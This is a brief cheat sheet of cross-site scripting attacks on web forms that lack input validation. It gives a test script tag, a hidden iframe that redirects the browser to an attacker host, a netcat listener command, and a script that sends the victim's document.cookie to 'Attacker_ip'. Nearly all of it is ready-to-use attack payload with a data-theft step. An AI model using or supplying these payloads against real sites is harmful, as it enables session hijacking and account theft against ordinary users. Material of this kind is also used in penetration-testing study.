## Goals
* To attack on non-validated user input.

## Check XSS
To enter scripts into user inputs
* Local XSS: `<script>Hi</script>`
* Browser redirection: `<iframe SRC="http://Attacker_IP/report" height = "0" width ="0"></iframe>`

To listen to remote connection from browser redirection
* In attacker machine, `nc -nlvp 80`

## Steal cookies
No need to have a bogus.php page
* `nc -nlvp 80`
* `<script>new Image().src="http://Attacker_ip/bogus.php?output="+document.cookie;</script>`